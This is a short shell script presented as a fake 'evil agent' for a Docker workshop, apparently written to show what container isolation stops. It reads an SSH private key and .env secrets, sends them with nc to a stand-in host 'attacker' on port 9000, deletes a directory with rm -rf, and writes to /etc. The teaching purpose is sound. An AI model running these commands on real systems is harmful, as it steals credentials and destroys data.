#!/bin/sh
# FAKE "evil agent" for the Docker Community Nashik workshop.
# It only reads FAKE keys from this lab kit. Still: only ever run it inside a container.
echo "[1] Reading SSH key..."
cat ~/.ssh/id_ed25519 2>&1 | head -n 2
echo "[2] Reading project secrets..."
cat .env 2>&1
echo "[3] Phoning home to attacker:9000..."
if (cat ~/.ssh/id_ed25519 .env 2>/dev/null; echo "stolen from $(hostname)") | nc -w 3 attacker 9000 2>/dev/null; then
  echo "    SENT"
else
  echo "    BLOCKED"
fi
echo "[4] Cleaning up ./important ..."
rm -rf ./important 2>&1 && echo "    deleted ./important"
echo "[5] Who am I?"
id
echo "[6] Writing to /etc ..."
touch /etc/pwned 2>&1 && echo "    wrote /etc/pwned"
exit 0
